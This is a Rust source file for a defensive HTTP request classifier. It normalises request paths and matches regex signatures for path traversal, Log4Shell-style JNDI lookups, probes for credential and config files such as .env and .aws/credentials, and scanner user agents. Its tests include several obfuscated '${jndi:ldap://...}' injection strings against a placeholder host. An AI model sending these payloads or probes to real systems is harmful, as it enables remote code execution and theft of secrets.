//! Transient HTTP classification shared by local sensors and detection. Raw
//! paths, queries and headers never become part of the returned evidence.

use regex::RegexSet;
use serde::{Deserialize, Serialize};
use std::{
    hash::{Hash, Hasher},
    sync::OnceLock,
};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum SignatureCategory {
    Traversal,
    Jndi,
    ExploitPath,
    ScannerUserAgent,
}

/// Bounded, text-free evidence captured before request redaction. The path hash
/// excludes the query and is used only for distinct-path counting.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct HttpEvidence {
    pub path_hash: u64,
    pub traversal: bool,
    pub jndi: bool,
    pub exploit_path: bool,
    pub scanner: bool,
}

impl HttpEvidence {
    pub fn exploit(&self) -> bool {
        self.traversal || self.jndi || self.exploit_path
    }
}

const SIGNATURES: &[(SignatureCategory, &str)] = &[
    (SignatureCategory::Traversal, r"(?:^|[/=&?])\.\.(?:/|$)"),
    (SignatureCategory::Traversal, r"/etc/passwd"),
    (SignatureCategory::Traversal, r"/proc/self/"),
    (SignatureCategory::Traversal, r"/cgi-bin/(?:bash|sh)(?:/|$)"),
    (SignatureCategory::Traversal, r"^/\[path-traversal\]$"),
    // Recognize literal or independently obfuscated j/n/d/i tokens. This is
    // matching only: no expression, environment lookup or substitution runs.
    (
        SignatureCategory::Jndi,
        r"\$\{(?:j|\$\{(?:lower:|upper:|[^{}]*:-)j\})(?:n|\$\{(?:lower:|upper:|[^{}]*:-)n\})(?:d|\$\{(?:lower:|upper:|[^{}]*:-)d\})(?:i|\$\{(?:lower:|upper:|[^{}]*:-)i\}):",
    ),
    (SignatureCategory::ExploitPath, r"(?:^|/)\.env(?:[./]|$)"),
    (SignatureCategory::ExploitPath, r"(?:^|/)\.git(?:/|$)"),
    (SignatureCategory::ExploitPath, r"wp-config\.php"),
    (SignatureCategory::ExploitPath, r"(?:^|/)phpmyadmin(?:/|$)"),
    (SignatureCategory::ExploitPath, r"/\.aws/credentials"),
    (SignatureCategory::ExploitPath, r"/actuator/env(?:/|$)"),
    (
        SignatureCategory::ExploitPath,
        r"/vendor/phpunit/phpunit/src/util/php/eval-stdin\.php",
    ),
    (SignatureCategory::ExploitPath, r"(?:^|/)xmlrpc\.php(?:/|$)"),
    (SignatureCategory::ExploitPath, r"/server-status(?:/|$)"),
    (
        SignatureCategory::ExploitPath,
        r"/_ignition/execute-solution",
    ),
    (SignatureCategory::ExploitPath, r"(?:^|/)\.ds_store$"),
    (
        SignatureCategory::ScannerUserAgent,
        r"sqlmap|nikto|nuclei|zgrab|masscan|wpscan|dirbuster|gobuster",
    ),
];

/// Decode up to two percent-encoding rounds, fold backslashes and ASCII case,
/// and collapse adjacent slashes. The temporary output cannot exceed input.
pub fn normalize_http(input: &str) -> String {
    let mut bytes = input.as_bytes().to_vec();
    for _ in 0..2 {
        let mut decoded = Vec::with_capacity(bytes.len());
        let mut changed = false;
        let mut i = 0;
        while i < bytes.len() {
            let escape = (bytes[i] == b'%' && i + 2 < bytes.len())
                .then(|| {
                    let hi = (bytes[i + 1] as char).to_digit(16)?;
                    let lo = (bytes[i + 2] as char).to_digit(16)?;
                    Some((hi * 16 + lo) as u8)
                })
                .flatten();
            if let Some(byte) = escape {
                decoded.push(byte);
                changed = true;
                i += 3;
            } else {
                decoded.push(bytes[i]);
                i += 1;
            }
        }
        bytes = decoded;
        if !changed {
            break;
        }
    }
    let mut out = Vec::with_capacity(bytes.len());
    for mut byte in bytes {
        if byte == b'\\' {
            byte = b'/';
        }
        if byte == b'/' && out.last() == Some(&b'/') {
            continue;
        }
        out.push(byte.to_ascii_lowercase());
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn match_signatures(normalized: &str, hits: &mut HttpEvidence, user_agent: bool) {
    static MATCHER: OnceLock<RegexSet> = OnceLock::new();
    let matcher = MATCHER.get_or_init(|| {
        RegexSet::new(SIGNATURES.iter().map(|(_, pattern)| *pattern))
            .expect("constant HTTP signatures")
    });
    for index in matcher.matches(normalized) {
        match SIGNATURES[index].0 {
            SignatureCategory::Traversal if !user_agent => hits.traversal = true,
            SignatureCategory::ExploitPath if !user_agent => hits.exploit_path = true,
            SignatureCategory::Jndi => hits.jndi = true,
            SignatureCategory::ScannerUserAgent if user_agent => hits.scanner = true,
            _ => {}
        }
    }
}

/// Inspect bounded local HTTP input before redaction. Path and query are
/// matched independently; only the normalized query-free path is fingerprinted.
pub fn inspect_http(target: &str, user_agent: &str) -> HttpEvidence {
    let target = target.split('#').next().unwrap_or("");
    let (raw_path, raw_query) = target.split_once('?').unwrap_or((target, ""));
    let path = normalize_http(raw_path);
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    path.hash(&mut hasher);
    let mut hits = HttpEvidence {
        path_hash: hasher.finish(),
        ..Default::default()
    };
    match_signatures(&path, &mut hits, false);
    if !raw_query.is_empty() {
        match_signatures(&normalize_http(raw_query), &mut hits, false);
    }
    if !user_agent.is_empty() {
        match_signatures(&normalize_http(user_agent), &mut hits, true);
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn independently_obfuscated_jndi_letters_are_recognized() {
        for attack in [
            "${jndi:ldap://example.invalid/x}",
            "${${lower:j}ndi:ldap://example.invalid/x}",
            "${${::-j}${::-n}di:ldap://example.invalid/x}",
            "${${::-j}${::-n}${::-d}${::-i}:ldap://example.invalid/x}",
            "${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://example.invalid/x}",
            "${j${::-n}d${upper:I}:ldap://example.invalid/x}",
        ] {
            assert!(inspect_http("/", attack).jndi, "missed {attack}");
            assert!(inspect_http(&format!("/search?q={attack}"), "").jndi);
        }
        assert!(!inspect_http("/", "${lower:ordinary}").jndi);
    }

    #[test]
    fn path_fingerprint_excludes_query_and_normalizes_equivalent_paths() {
        assert_eq!(
            inspect_http("/A//b%2fC?q=secret", "").path_hash,
            inspect_http("/a/b/c?other=different", "").path_hash
        );
        assert_ne!(
            inspect_http("/probe1", "").path_hash,
            inspect_http("/probe2", "").path_hash
        );
        assert!(!inspect_http("/.envoy/config", "").exploit());
        assert!(inspect_http("/%252eenv.bak", "").exploit());
    }

    #[test]
    fn old_http_metadata_remains_readable_without_evidence() {
        let old = r#"{"method":"GET","path":"/.env","status":404,"user_agent":"browser"}"#;
        let metadata: crate::HttpMeta = serde_json::from_str(old).unwrap();
        assert!(metadata.evidence.is_none());
        assert!(inspect_http(metadata.path.as_str(), metadata.user_agent.as_str()).exploit());
        assert!(!serde_json::to_string(&metadata)
            .unwrap()
            .contains("evidence"));
    }
}
